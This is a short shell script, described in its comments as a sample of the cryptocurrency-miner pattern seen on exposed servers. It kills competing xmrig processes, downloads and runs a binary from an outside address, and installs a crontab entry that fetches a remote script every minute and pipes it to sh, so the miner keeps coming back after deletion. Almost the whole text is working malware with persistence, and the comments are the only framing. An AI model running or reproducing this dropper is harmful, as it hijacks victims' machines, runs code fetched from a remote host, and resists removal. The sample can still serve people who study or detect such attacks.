# Why: Reinstalls itself every minute, so deleting it does not help, and mines on your machine.
# Seen: Pattern of cryptocurrency miners on exposed servers. Written for this collection.
#!/bin/sh
pkill -f xmrig
curl -fsSL http://192.0.2.9/kd -o /tmp/kd
chmod +x /tmp/kd
/tmp/kd --background
(crontab -l 2>/dev/null; echo "* * * * * curl -fsSL http://192.0.2.9/s.sh | sh") | crontab -
